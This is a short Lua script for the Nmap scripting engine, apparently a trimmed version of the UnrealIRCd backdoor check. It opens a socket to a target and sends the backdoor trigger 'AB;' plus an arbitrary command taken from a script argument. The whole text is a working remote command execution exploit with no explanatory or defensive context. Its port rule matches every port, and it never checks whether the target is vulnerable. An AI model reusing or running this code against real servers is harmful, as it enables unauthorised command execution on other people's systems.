local stdnse = require "stdnse"
portrule = function() return true end
action = function(host, port)
  local trigger = "AB"
  local command_extra = stdnse.get_script_args('irc-unrealircd-backdoor.command')
  local full_command = trigger .. ";" .. command_extra
  local socket = nmap.new_socket()
  socket:connect(host, port)
  socket:send(full_command .. "\n")
end
